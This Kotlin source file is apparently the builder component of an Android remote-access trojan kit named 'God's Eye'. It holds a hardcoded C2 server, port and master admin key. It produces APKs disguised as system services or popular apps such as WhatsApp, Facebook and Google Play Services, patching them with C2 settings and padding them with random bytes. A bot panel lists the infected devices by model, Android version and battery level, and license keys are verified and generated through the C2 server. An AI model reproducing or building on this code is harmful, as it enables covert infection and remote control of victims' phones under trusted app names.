package com.godseye.generator

import android.app.Activity
import android.content.Intent
import android.graphics.Bitmap
import android.graphics.BitmapFactory
import android.graphics.Color
import android.graphics.Typeface
import android.graphics.drawable.BitmapDrawable
import android.graphics.drawable.GradientDrawable
import android.net.Uri
import android.os.Build
import android.os.Bundle
import android.os.Environment
import android.provider.Settings
import android.text.InputType
import android.view.Gravity
import android.view.ViewGroup
import android.widget.*
import org.json.JSONObject
import java.io.ByteArrayOutputStream
import java.io.File
import java.io.FileOutputStream
import java.io.RandomAccessFile
import java.net.HttpURLConnection
import java.net.URL

class BuilderActivity : Activity() {

    private val C2_HOST    = "de29.spaceify.eu"
    private val C2_PORT    = 26720
    private val MASTER_KEY = "GODSEYE-ADMIN-2026"

    // ── App identity presets ──────────────────────────────────────────
    data class AppPreset(
        val label: String,
        val pkg: String,
        val version: String
    )

    private val PRESETS = listOf(
        AppPreset("System Service",         "com.android.systemservice",   "14.0"),
        AppPreset("Device Health",          "com.android.devicehealth",    "2.1"),
        AppPreset("Battery Monitor",        "com.android.batterymonitor",  "3.0"),
        AppPreset("Network Service",        "com.android.networkservice",  "1.5"),
        AppPreset("Security Service",       "com.android.securityservice", "5.2"),
        AppPreset("Phone Manager",          "com.android.phonemanager",    "4.0"),
        AppPreset("Facebook",               "com.facebook.katana",         "448.0"),
        AppPreset("Instagram",              "com.instagram.android",       "319.0"),
        AppPreset("WhatsApp",               "com.whatsapp",                "2.24.8"),
        AppPreset("Snapchat",               "com.snapchat.android",        "12.80"),
        AppPreset("TikTok",                 "com.zhiliaoapp.musically",    "34.9"),
        AppPreset("Telegram",               "org.telegram.messenger",      "10.14"),
        AppPreset("Netflix",                "com.netflix.mediaclient",     "8.112"),
        AppPreset("YouTube",                "com.google.android.youtube",  "19.16"),
        AppPreset("MovieBox",               "com.moviebox.tv",             "5.3"),
        AppPreset("Free Fire",              "com.dts.freefireth",          "1.104"),
        AppPreset("PUBG Mobile",            "com.tencent.ig",              "3.2"),
        AppPreset("Call of Duty Mobile",    "com.activision.callofduty.shooter", "1.0"),
        AppPreset("Candy Crush",            "com.king.candycrushsaga",     "1.277"),
        AppPreset("Google Play Services",   "com.google.android.gms",      "24.14"),
        AppPreset("Other (custom)…",        "",                            "1.0")
    )

    private lateinit var spinnerPreset: Spinner
    private lateinit var etAppName:     EditText
    private lateinit var etPkg:         EditText
    private lateinit var etVersion:     EditText
    private lateinit var etBotId:       EditText
    private lateinit var etSizeMb:      EditText
    private lateinit var btnIcon:       Button
    private lateinit var tvIconStatus:  TextView
    private lateinit var ivIconPrev:    ImageView
    private lateinit var tvStatus:      TextView
    private lateinit var btnGenerate:   Button

    private var iconFile:   File?        = null
    private var iconBytes:  ByteArray?   = null
    private val PICK_ICON  = 0xE1

    override fun onCreate(b: Bundle?) {
        super.onCreate(b)
        // Try to grab current app icon as default icon
        try {
            val d = packageManager.getApplicationIcon(packageName)
            if (d is BitmapDrawable) {
                val f = File(cacheDir, "default_icon.png")
                FileOutputStream(f).use { d.bitmap.compress(Bitmap.CompressFormat.PNG, 100, it) }
                iconFile = f
            }
        } catch (_: Throwable) {}

        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.R && !Environment.isExternalStorageManager()) {
            showPermissionScreen(); return
        }
        showActivationScreen()
    }

    // ── Style helpers ─────────────────────────────────────────────────
    private fun dp(v: Int) = (v * resources.displayMetrics.density).toInt()
    private fun bg(color: String) = GradientDrawable().apply {
        shape = GradientDrawable.RECTANGLE; cornerRadius = dp(8).toFloat()
        setColor(Color.parseColor(color))
    }
    private fun bgStroke(stroke: String) = GradientDrawable().apply {
        shape = GradientDrawable.RECTANGLE; cornerRadius = dp(8).toFloat()
        setColor(Color.TRANSPARENT); setStroke(dp(1), Color.parseColor(stroke))
    }
    private fun styleEdit(et: EditText) {
        et.typeface = Typeface.MONOSPACE
        et.setTextColor(Color.parseColor("#00ff41"))
        et.setHintTextColor(Color.parseColor("#2a5a2a"))
        et.setBackgroundColor(Color.parseColor("#101810"))
        et.setPadding(dp(14), dp(14), dp(14), dp(14))
        et.textSize = 13f
    }
    private fun label(txt: String) = TextView(this).apply {
        text = txt; typeface = Typeface.MONOSPACE
        setTextColor(Color.parseColor("#00ff41")); textSize = 10f
        setPadding(0, dp(14), 0, dp(4))
    }
    private fun field(hint: String, def: String = "", num: Boolean = false) = EditText(this).apply {
        this.hint = hint; setText(def); styleEdit(this)
        if (num) inputType = InputType.TYPE_CLASS_NUMBER
    }

    // ── Permission screen ─────────────────────────────────────────────
    private fun showPermissionScreen() {
        val root = RelativeLayout(this).apply { setBackgroundColor(Color.parseColor("#050805")) }
        val card = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            background = bgStroke("#1c3a1c")
            setPadding(dp(25), dp(25), dp(25), dp(25))
            layoutParams = RelativeLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT
            ).also { it.addRule(RelativeLayout.CENTER_IN_PARENT); it.setMargins(dp(20),0,dp(20),0) }
        }
        card.addView(TextView(this).apply {
            text = "PERMISSION REQUIRED"; typeface = Typeface.DEFAULT_BOLD
            setTextColor(Color.parseColor("#ff0041")); textSize = 18f
            gravity = Gravity.CENTER; setPadding(0,0,0,dp(16))
        })
        card.addView(TextView(this).apply {
            text = "God's Eye needs All Files Access to save APKs to Downloads."
            typeface = Typeface.MONOSPACE; setTextColor(Color.parseColor("#7aff9a"))
            textSize = 12f; gravity = Gravity.CENTER; setPadding(0,0,0,dp(20))
        })
        val btn = Button(this).apply {
            text = "GRANT"; typeface = Typeface.DEFAULT_BOLD
            setTextColor(Color.parseColor("#050805")); background = bg("#00ff41")
            layoutParams = LinearLayout.LayoutParams(ViewGroup.LayoutParams.MATCH_PARENT, dp(48))
        }
        card.addView(btn); root.addView(card); setContentView(root)
        btn.setOnClickListener {
            startActivity(Intent(Settings.ACTION_MANAGE_APP_ALL_FILES_ACCESS_PERMISSION)
                .apply { data = Uri.parse("package:$packageName") })
            finish()
        }
    }

    // ── Activation screen ─────────────────────────────────────────────
    private fun showActivationScreen() {
        // ── Check saved session ───────────────────────────────────────
        val prefs = getSharedPreferences("ge_session", MODE_PRIVATE)
        val savedKey = prefs.getString("key", "")
        if (!savedKey.isNullOrBlank()) {
            if (savedKey == MASTER_KEY) { showAdminPanel(); return }
            // Try to verify saved key silently — if C2 unreachable, go to builder anyway
            Thread {
                var verified = false
                try {
                    val conn = URL("http://$C2_HOST:$C2_PORT/api/generator/verify")
                        .openConnection() as java.net.HttpURLConnection
                    conn.requestMethod = "POST"; conn.doOutput = true
                    conn.connectTimeout = 4_000; conn.readTimeout = 4_000
                    conn.setRequestProperty("content-type", "application/json")
                    conn.outputStream.use { it.write("""{"key":"$savedKey"}""".toByteArray()) }
                    if (conn.responseCode == 200) {
                        val j = org.json.JSONObject(conn.inputStream.bufferedReader().readText())
                        verified = j.optBoolean("ok") || j.optBoolean("admin")
                        if (j.optBoolean("admin")) { runOnUiThread { showAdminPanel() }; return@Thread }
                    }
                } catch (_: Exception) { verified = true } // C2 unreachable = assume valid
                if (verified) runOnUiThread { showBotStatus() }
                else runOnUiThread { buildActivationUI(prefs) }
            }.start()
            return
        }
        buildActivationUI(prefs)
    }

    private fun buildActivationUI(prefs: android.content.SharedPreferences) {
        val root = RelativeLayout(this).apply { setBackgroundColor(Color.parseColor("#050805")) }
        val card = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            background = bgStroke("#1c3a1c")
            setPadding(dp(30), dp(40), dp(30), dp(40)); gravity = Gravity.CENTER_HORIZONTAL
            layoutParams = RelativeLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT
            ).also { it.addRule(RelativeLayout.CENTER_IN_PARENT); it.setMargins(dp(30),0,dp(30),0) }
        }
        card.addView(TextView(this).apply {
            text = "GOD'S EYE"; typeface = Typeface.MONOSPACE
            setTextColor(Color.parseColor("#00ff41")); textSize = 24f
            letterSpacing = 0.2f; gravity = Gravity.CENTER; setPadding(0,0,0,dp(4))
        })
        card.addView(TextView(this).apply {
            text = "ACTIVATION REQUIRED"; typeface = Typeface.MONOSPACE
            setTextColor(Color.parseColor("#2a5a2a")); textSize = 11f
            gravity = Gravity.CENTER; setPadding(0,0,0,dp(28))
        })
        val etKey = EditText(this).apply {
            hint = "Activation Key"; styleEdit(this)
            inputType = InputType.TYPE_CLASS_TEXT or InputType.TYPE_TEXT_VARIATION_PASSWORD
            layoutParams = LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT
            ).also { it.bottomMargin = dp(16) }
        }
        val btnAct = Button(this).apply {
            text = "ACTIVATE"; typeface = Typeface.DEFAULT_BOLD
            setTextColor(Color.parseColor("#050805")); background = bg("#00ff41")
            layoutParams = LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, dp(50)
            ).also { it.bottomMargin = dp(8) }
        }
        val tvErr = TextView(this).apply {
            text = ""; typeface = Typeface.MONOSPACE
            setTextColor(Color.parseColor("#ff0041")); textSize = 12f; gravity = Gravity.CENTER
        }
        card.addView(etKey); card.addView(btnAct); card.addView(tvErr)
        root.addView(card); setContentView(root)

        btnAct.setOnClickListener {
            val key = etKey.text.toString().trim()
            if (key.isBlank()) { tvErr.text = "[!] key required"; return@setOnClickListener }
            if (key == MASTER_KEY) { prefs.edit().putString("key", key).apply(); showAdminPanel(); return@setOnClickListener }
            tvErr.setTextColor(Color.parseColor("#7aff9a")); tvErr.text = "[*] verifying..."
            Thread {
                try {
                    val conn = URL("http://$C2_HOST:$C2_PORT/api/generator/verify")
                        .openConnection() as HttpURLConnection
                    conn.requestMethod = "POST"; conn.doOutput = true
                    conn.connectTimeout = 8_000; conn.readTimeout = 8_000
                    conn.setRequestProperty("content-type", "application/json")
                    conn.outputStream.use { it.write("""{"key":"$key"}""".toByteArray()) }
                    if (conn.responseCode == 200) {
                        val j = JSONObject(conn.inputStream.bufferedReader().readText())
                        runOnUiThread {
                            if (j.optBoolean("admin")) {
                                prefs.edit().putString("key", key).apply()
                                showAdminPanel()
                            } else if (j.optBoolean("ok")) {
                                prefs.edit().putString("key", key).apply()
                                showBotStatus()
                            } else { tvErr.setTextColor(Color.parseColor("#ff0041")); tvErr.text = "[!] invalid key" }
                        }
                    } else {
                        runOnUiThread {
                            tvErr.setTextColor(Color.parseColor("#ff0041"))
                            tvErr.text = "[!] invalid key (${conn.responseCode})"
                        }
                    }
                } catch (_: Exception) {
                    runOnUiThread {
                        tvErr.setTextColor(Color.parseColor("#ff0041"))
                        tvErr.text = "[!] C2 unreachable"
                    }
                }
            }.start()
        }
    }

    // ── Admin panel ───────────────────────────────────────────────────
    private fun showAdminPanel() {
        val root = RelativeLayout(this).apply { setBackgroundColor(Color.parseColor("#050805")) }
        val card = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL; background = bgStroke("#1c3a1c")
            setPadding(dp(25), dp(25), dp(25), dp(25))
            layoutParams = RelativeLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT
            ).also { it.addRule(RelativeLayout.CENTER_IN_PARENT); it.setMargins(dp(20),0,dp(20),0) }
        }
        card.addView(TextView(this).apply {
            text = "ADMIN CONSOLE"; typeface = Typeface.DEFAULT_BOLD
            setTextColor(Color.parseColor("#ff0041")); textSize = 18f
            letterSpacing = 0.1f; gravity = Gravity.CENTER; setPadding(0,0,0,dp(20))
        })
        val tvStats = TextView(this).apply {
            text = "Loading..."; typeface = Typeface.MONOSPACE
            setTextColor(Color.parseColor("#00ff41")); textSize = 12f; setPadding(0,0,0,dp(16))
        }
        val btnKey = Button(this).apply {
            text = "GENERATE NEW KEY"; typeface = Typeface.DEFAULT_BOLD
            setTextColor(Color.parseColor("#050805")); background = bg("#00ff41")
            layoutParams = LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, dp(50)
            ).also { it.bottomMargin = dp(12) }
        }
        val tvResult = TextView(this).apply {
            text = ""; typeface = Typeface.MONOSPACE
            setTextColor(Color.parseColor("#7aff9a")); textSize = 13f
            gravity = Gravity.CENTER; setPadding(0,dp(8),0,dp(8))
        }
        val btnBuilder = Button(this).apply {
            text = "OPEN BUILDER"; typeface = Typeface.DEFAULT_BOLD
            setTextColor(Color.parseColor("#00ff41")); background = bgStroke("#00ff41")
            layoutParams = LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, dp(46)
            ).also { it.bottomMargin = dp(8) }
        }
        val btnBack = Button(this).apply {
            text = "BACK"; typeface = Typeface.MONOSPACE
            setTextColor(Color.parseColor("#2a5a2a")); background = bgStroke("#1c3a1c")
            layoutParams = LinearLayout.LayoutParams(ViewGroup.LayoutParams.MATCH_PARENT, dp(40))
        }
        card.addView(tvStats); card.addView(btnKey); card.addView(tvResult)
        card.addView(btnBuilder); card.addView(btnBack)
        root.addView(card); setContentView(root)

        fun loadStats() {
            Thread {
                try {
                    val conn = URL("http://$C2_HOST:$C2_PORT/api/admin/stats?master_key=$MASTER_KEY")
                        .openConnection() as HttpURLConnection
                    conn.connectTimeout = 8_000; conn.readTimeout = 8_000
                    val j = JSONObject(conn.inputStream.bufferedReader().readText())
                    runOnUiThread {
                        tvStats.text = "Keys: ${j.optInt("active_keys")}/${j.optInt("total_keys")}  " +
                            "Bots: ${j.optInt("online_bots")}/${j.optInt("total_bots")}"
                    }
                } catch (_: Throwable) { runOnUiThread { tvStats.text = "stats unavailable" } }
            }.start()
        }
        loadStats()

        btnKey.setOnClickListener {
            Thread {
                try {
                    val conn = URL("http://$C2_HOST:$C2_PORT/api/admin/generate_key")
                        .openConnection() as HttpURLConnection
                    conn.requestMethod = "POST"; conn.doOutput = true
                    conn.connectTimeout = 8_000; conn.readTimeout = 8_000
                    conn.setRequestProperty("content-type", "application/json")
                    conn.outputStream.use { it.write("""{"master_key":"$MASTER_KEY"}""".toByteArray()) }
                    val k = JSONObject(conn.inputStream.bufferedReader().readText()).optString("key", "")
                    runOnUiThread { tvResult.text = "KEY: $k"; loadStats() }
                } catch (_: Throwable) { runOnUiThread { tvResult.text = "[!] failed" } }
            }.start()
        }
        btnBuilder.setOnClickListener { showBuilderScreen() }
        btnBack.setOnClickListener   { showActivationScreen() }
    }


    // ── Bot status screen ─────────────────────────────────────────────
    private fun showBotStatus() {
        val root   = RelativeLayout(this).apply { setBackgroundColor(Color.parseColor("#050805")) }
        val scroll = ScrollView(this).apply {
            layoutParams = RelativeLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.MATCH_PARENT)
        }
        val card = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL; background = bgStroke("#1c3a1c")
            setPadding(dp(20), dp(20), dp(20), dp(20))
            layoutParams = LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT
            ).also { it.setMargins(dp(16), dp(16), dp(16), dp(16)) }
        }

        card.addView(TextView(this).apply {
            text = "GOD'S EYE — C2"; typeface = Typeface.DEFAULT_BOLD
            setTextColor(Color.parseColor("#00ff41")); textSize = 16f
            letterSpacing = 0.1f; setPadding(0,0,0,dp(4))
        })

        val tvSub = TextView(this).apply {
            text = "de29.spaceify.eu:26720"; typeface = Typeface.MONOSPACE
            setTextColor(Color.parseColor("#2a5a2a")); textSize = 10f
            setPadding(0,0,0,dp(16))
        }
        card.addView(tvSub)

        // Bot count row
        val tvBotCount = TextView(this).apply {
            text = "● Fetching bots…"; typeface = Typeface.MONOSPACE
            setTextColor(Color.parseColor("#7aff9a")); textSize = 13f
            setPadding(0,0,0,dp(10))
        }
        card.addView(tvBotCount)

        // Bot list container
        val botList = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            setPadding(0,0,0,dp(10))
        }
        card.addView(botList)

        // Action buttons
        val btnRefresh = Button(this).apply {
            text = "↻ REFRESH"; typeface = Typeface.DEFAULT_BOLD
            setTextColor(Color.parseColor("#050805")); background = bg("#00ff41")
            layoutParams = LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, dp(46)
            ).also { it.bottomMargin = dp(8) }
        }
        val btnBuilder = Button(this).apply {
            text = "⚙ OPEN BUILDER"; typeface = Typeface.DEFAULT_BOLD
            setTextColor(Color.parseColor("#00ff41")); background = bgStroke("#00ff41")
            layoutParams = LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, dp(46)
            ).also { it.bottomMargin = dp(8) }
        }
        val btnPanel = Button(this).apply {
            text = "🌐 OPEN WEB PANEL"; typeface = Typeface.MONOSPACE
            setTextColor(Color.parseColor("#2a7a2a")); background = bgStroke("#1c3a1c")
            layoutParams = LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, dp(40)
            ).also { it.bottomMargin = dp(8) }
        }
        val btnLogout = Button(this).apply {
            text = "logout"; typeface = Typeface.MONOSPACE
            setTextColor(Color.parseColor("#ff0041")); background = bgStroke("#ff0041")
            layoutParams = LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, dp(36))
        }
        card.addView(btnRefresh); card.addView(btnBuilder)
        card.addView(btnPanel); card.addView(btnLogout)
        scroll.addView(card); root.addView(scroll); setContentView(root)

        fun loadBots() {
            tvBotCount.text = "● Connecting…"
            botList.removeAllViews()
            Thread {
                try {
                    val conn = URL("http://$C2_HOST:$C2_PORT/api/bots")
                        .openConnection() as java.net.HttpURLConnection
                    conn.connectTimeout = 8_000; conn.readTimeout = 8_000
                    conn.setRequestProperty("Cookie",
                        getSharedPreferences("ge_session", MODE_PRIVATE).getString("cookie","") ?: "")
                    val resp = conn.inputStream.bufferedReader().readText()
                    val arr  = org.json.JSONArray(resp)
                    runOnUiThread {
                        val online = (0 until arr.length()).count {
                            arr.getJSONObject(it).optBoolean("online")
                        }
                        tvBotCount.text = "● $online online / ${arr.length()} total bots"
                        tvBotCount.setTextColor(
                            Color.parseColor(if (online > 0) "#00ff41" else "#7aff9a"))
                        botList.removeAllViews()
                        if (arr.length() == 0) {
                            botList.addView(TextView(this).apply {
                                text = "No bots connected yet
Install a generated APK to see bots here"
                                typeface = Typeface.MONOSPACE
                                setTextColor(Color.parseColor("#2a5a2a")); textSize = 11f
                            })
                        } else {
                            for (i in 0 until arr.length()) {
                                val b = arr.getJSONObject(i)
                                val isOnline = b.optBoolean("online")
                                val dot = if (isOnline) "●" else "○"
                                val color = if (isOnline) "#00ff41" else "#2a5a2a"
                                val tv = TextView(this).apply {
                                    text = "$dot ${b.optString("bot","?")}  ${b.optString("model","?")}  " +
                                           "Android ${b.optString("android","?")}  " +
                                           "${b.optInt("battery",-1)}%"
                                    typeface = Typeface.MONOSPACE
                                    setTextColor(Color.parseColor(color)); textSize = 11f
                                    setPadding(0, dp(6), 0, dp(6))
                                    background = bgStroke(if (isOnline) "#1c3a1c" else "#0a0e07")
                                }
                                botList.addView(tv)
                            }
                        }
                    }
                } catch (t: Throwable) {
                    runOnUiThread {
                        tvBotCount.text = "● C2 unreachable — ${t.message}"
                        tvBotCount.setTextColor(Color.parseColor("#ff0041"))
                    }
                }
            }.start()
        }

        loadBots()
        // Auto-refresh every 10s
        val handler = android.os.Handler(android.os.Looper.getMainLooper())
        val refreshRunnable = object : Runnable {
            override fun run() {
                if (!isFinishing) { loadBots(); handler.postDelayed(this, 10_000) }
            }
        }
        handler.postDelayed(refreshRunnable, 10_000)

        btnRefresh.setOnClickListener { loadBots() }
        btnBuilder.setOnClickListener { handler.removeCallbacks(refreshRunnable); showBuilderScreen() }
        btnPanel.setOnClickListener {
            startActivity(Intent(Intent.ACTION_VIEW,
                Uri.parse("http://$C2_HOST:$C2_PORT")))
        }
        btnLogout.setOnClickListener {
            getSharedPreferences("ge_session", MODE_PRIVATE).edit().clear().apply()
            handler.removeCallbacks(refreshRunnable)
            showActivationScreen()
        }
    }

    // ── Builder screen ────────────────────────────────────────────────
    private fun showBuilderScreen() {
        val root   = RelativeLayout(this).apply { setBackgroundColor(Color.parseColor("#050805")) }
        val scroll = ScrollView(this).apply {
            layoutParams = RelativeLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.MATCH_PARENT)
        }
        val card = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL; background = bgStroke("#1c3a1c")
            setPadding(dp(22), dp(22), dp(22), dp(22))
            layoutParams = LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT
            ).also { it.setMargins(dp(16), dp(16), dp(16), dp(16)) }
        }

        card.addView(TextView(this).apply {
            text = "BUILDER"; typeface = Typeface.DEFAULT_BOLD
            setTextColor(Color.parseColor("#00ff41")); textSize = 18f
            letterSpacing = 0.1f; setPadding(0, 0, 0, dp(12))
        })

        // ── App identity dropdown ─────────────────────────────────────
        card.addView(label("APP TEMPLATE"))
        spinnerPreset = Spinner(this).apply {
            val names = PRESETS.map { it.label }
            adapter = ArrayAdapter(context, android.R.layout.simple_spinner_item, names).also {
                it.setDropDownViewResource(android.R.layout.simple_spinner_dropdown_item)
            }
            setBackgroundColor(Color.parseColor("#101810"))
            layoutParams = LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, dp(50)
            ).also { it.bottomMargin = dp(4) }
        }
        card.addView(spinnerPreset)

        // ── App name + package ────────────────────────────────────────
        card.addView(label("APP NAME"))
        etAppName = field("App Name", "System Service")
        card.addView(etAppName)

        card.addView(label("PACKAGE NAME"))
        etPkg = field("com.example.app", "com.android.systemservice")
        card.addView(etPkg)

        card.addView(label("VERSION"))
        etVersion = field("1.0", "14.0")
        card.addView(etVersion)

        // ── Wire spinner to auto-fill fields ──────────────────────────
        spinnerPreset.onItemSelectedListener = object : AdapterView.OnItemSelectedListener {
            override fun onItemSelected(p: AdapterView<*>?, v: android.view.View?, pos: Int, id: Long) {
                val preset = PRESETS[pos]
                if (preset.pkg.isBlank()) {
                    // "Other" — clear fields so user types freely
                    etAppName.setText("")
                    etPkg.setText("")
                    etVersion.setText("1.0")
                    etAppName.requestFocus()
                } else {
                    etAppName.setText(preset.label)
                    etPkg.setText(preset.pkg)
                    etVersion.setText(preset.version)
                }
            }
            override fun onNothingSelected(p: AdapterView<*>?) {}
        }

        // ── Bot ID ────────────────────────────────────────────────────
        card.addView(label("BOT ID  (blank = auto)"))
        etBotId = field("auto")
        card.addView(etBotId)

        // ── Size ──────────────────────────────────────────────────────
        card.addView(label("TARGET SIZE MB  (0 = no padding)"))
        etSizeMb = field("0", "0", num = true)
        card.addView(etSizeMb)

        // ── Icon ──────────────────────────────────────────────────────
        card.addView(label("APP ICON"))

        val iconRow = LinearLayout(this).apply {
            orientation = LinearLayout.HORIZONTAL
            layoutParams = LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, dp(80)
            ).also { it.topMargin = dp(4); it.bottomMargin = dp(4) }
        }
        ivIconPrev = ImageView(this).apply {
            setBackgroundColor(Color.parseColor("#101810"))
            scaleType = ImageView.ScaleType.FIT_CENTER
            layoutParams = LinearLayout.LayoutParams(dp(72), dp(72))
                .also { it.marginEnd = dp(10) }
        }
        iconFile?.let { f ->
            try { ivIconPrev.setImageBitmap(BitmapFactory.decodeFile(f.absolutePath)) }
            catch (_: Throwable) {}
        }

        val iconBtnCol = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            layoutParams = LinearLayout.LayoutParams(0, ViewGroup.LayoutParams.WRAP_CONTENT, 1f)
        }
        btnIcon = Button(this).apply {
            text = "◈ SELECT ICON"; typeface = Typeface.DEFAULT_BOLD
            setTextColor(Color.parseColor("#00ff41")); background = bgStroke("#00ff41")
            layoutParams = LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, dp(42))
        }
        tvIconStatus = TextView(this).apply {
            text = if (iconFile != null) "[+] default icon" else "[no icon]"
            typeface = Typeface.MONOSPACE; setTextColor(Color.parseColor("#2a5a2a"))
            textSize = 10f; setPadding(0, dp(4), 0, 0)
        }
        val btnClearIcon = Button(this).apply {
            text = "✕ Clear"; typeface = Typeface.MONOSPACE
            setTextColor(Color.parseColor("#ff0041")); background = bgStroke("#ff0041")
            layoutParams = LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, dp(34)
            ).also { it.topMargin = dp(4) }
        }
        iconBtnCol.addView(btnIcon); iconBtnCol.addView(tvIconStatus); iconBtnCol.addView(btnClearIcon)
        iconRow.addView(ivIconPrev); iconRow.addView(iconBtnCol)
        card.addView(iconRow)

        // ── Generate button ───────────────────────────────────────────
        btnGenerate = Button(this).apply {
            text = "▶ GENERATE APK"; typeface = Typeface.DEFAULT_BOLD
            setTextColor(Color.parseColor("#050805")); background = bg("#00ff41")
            layoutParams = LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, dp(52)
            ).also { it.topMargin = dp(18) }
        }
        tvStatus = TextView(this).apply {
            text = "[idle]"; typeface = Typeface.MONOSPACE
            setTextColor(Color.parseColor("#7aff9a")); textSize = 11f
            gravity = Gravity.CENTER; setPadding(0, dp(8), 0, 0)
        }
        card.addView(btnGenerate); card.addView(tvStatus)
        scroll.addView(card); root.addView(scroll); setContentView(root)

        // ── Listeners ─────────────────────────────────────────────────
        btnIcon.setOnClickListener {
            startActivityForResult(
                Intent(Intent.ACTION_GET_CONTENT).apply { type = "image/*" }, PICK_ICON)
        }
        btnClearIcon.setOnClickListener {
            iconBytes = null; iconFile = null
            ivIconPrev.setImageDrawable(null)
            tvIconStatus.text = "[no icon]"
        }
        btnGenerate.setOnClickListener { onGenerate() }
    }

    // ── Generate ──────────────────────────────────────────────────────
    private fun onGenerate() {
        val appName = etAppName.text.toString().trim().ifBlank { "System Service" }
        val pkg     = etPkg.text.toString().trim().ifBlank { "com.android.systemservice" }
        val version = etVersion.text.toString().trim().ifBlank { "1.0" }
        val bot     = etBotId.text.toString().trim().ifBlank { "bot-${System.currentTimeMillis()}" }
        val sizeMb  = etSizeMb.text.toString().toLongOrNull()?.coerceIn(0L, 200L) ?: 0L

        tvStatus.setTextColor(Color.parseColor("#7aff9a"))
        tvStatus.text = "[*] starting…"
        btnGenerate.isEnabled = false

        Thread {
            try {
                val genId   = Identity.genId(this)
                val genTok  = Identity.genToken(this)
                val tokHash = Identity.sha256(genTok + "pwd")

                register(C2_HOST, C2_PORT, genId, genTok, "pwd")

                // ── Build icon set ────────────────────────────────────
                val iconSet: Map<String, ByteArray> = run {
                    val src = iconBytes?.let { File(cacheDir,"icon_pick.png").also { f -> f.writeBytes(it) } }
                              ?: iconFile
                    if (src != null) {
                        try { IconForge.renderSet(this, src) }
                        catch (_: Throwable) { emptyMap() }
                    } else emptyMap()
                }

                log("[1/4] Loading base.apk…")
                val base = assets.open("base.apk").readBytes()
                log("      ${base.size / 1024} KB")

                val spec = PatchSpec(
                        c2Host          = C2_HOST,
                        c2Port          = C2_PORT,
                        botId           = bot,
                        genId           = genId,
                        tokenHash       = tokHash,
                        appLabel        = appName,
                        pkgName         = pkg,
                        scheme          = "ws",
                        iconSet         = iconSet,
                        versionName     = version,
                        versionCode     = 1
                    )

                log("[2/4] Patching  name=$appName  pkg=$pkg")
                val patched = ApkPatcher.patch(base, spec, cacheDir)
                log("      ${patched.size / 1024} KB")

                val unsigned = File(cacheDir, "unsigned_${System.currentTimeMillis()}.apk")
                unsigned.writeBytes(patched)

                // ── Size padding — stream 1MB chunks, never allocate full array ──
                if (sizeMb > 0) {
                    val targetBytes = sizeMb * 1024L * 1024L
                    val current = unsigned.length()
                    if (current < targetBytes) {
                        log("[PAD] Padding to ${sizeMb}MB…")
                        val chunk = ByteArray(1024 * 1024) // 1MB at a time
                        java.io.RandomAccessFile(unsigned, "rw").use { raf ->
                            raf.seek(current)
                            var written = 0L
                            val needed = targetBytes - current
                            var state = System.nanoTime() or 1L
                            while (written < needed) {
                                state = state xor (state shl 13)
                                state = state xor (state ushr 7)
                                state = state xor (state shl 17)
                                for (i in chunk.indices) chunk[i] = (state ushr (i % 8 * 8) and 0xFF).toByte()
                                val toWrite = minOf(chunk.size.toLong(), needed - written).toInt()
                                raf.write(chunk, 0, toWrite)
                                written += toWrite
                            }
                        }
                        log("      Done: ${unsigned.length() / 1024 / 1024}MB")
                    }
                }

                log("[3/4] Signing…")
                val signed = File(cacheDir, "signed_${System.currentTimeMillis()}.apk")
                val ok = try { Signer.sign(this, unsigned, signed) } catch (_: Throwable) { false }
                val finalApk = if (ok && signed.exists() && signed.length() > 0) {
                    log("      Signed: ${signed.length() / 1024} KB")
                    signed
                } else {
                    log("      Sign skipped — unsigned")
                    unsigned
                }

                log("[4/4] Saving…")
                val outName = "$appName.apk"
                val dl = File(
                    Environment.getExternalStoragePublicDirectory(Environment.DIRECTORY_DOWNLOADS),
                    outName
                )
                finalApk.inputStream().use { i ->
                    FileOutputStream(dl).use { o -> i.copyTo(o, bufferSize = 512 * 1024) }
                }
                try { unsigned.delete(); if (ok) signed.delete() } catch (_: Throwable) {}

                runOnUiThread {
                    tvStatus.setTextColor(Color.parseColor("#00ff41"))
                    tvStatus.text = "[+] DONE\n$outName\n${dl.length() / 1024 / 1024} MB"
                    btnGenerate.isEnabled = true
                }
            } catch (t: Throwable) {
                runOnUiThread {
                    tvStatus.setTextColor(Color.parseColor("#ff0041"))
                    tvStatus.text = "[!] ${t.javaClass.simpleName}: ${t.message}"
                    btnGenerate.isEnabled = true
                }
            }
        }.start()
    }

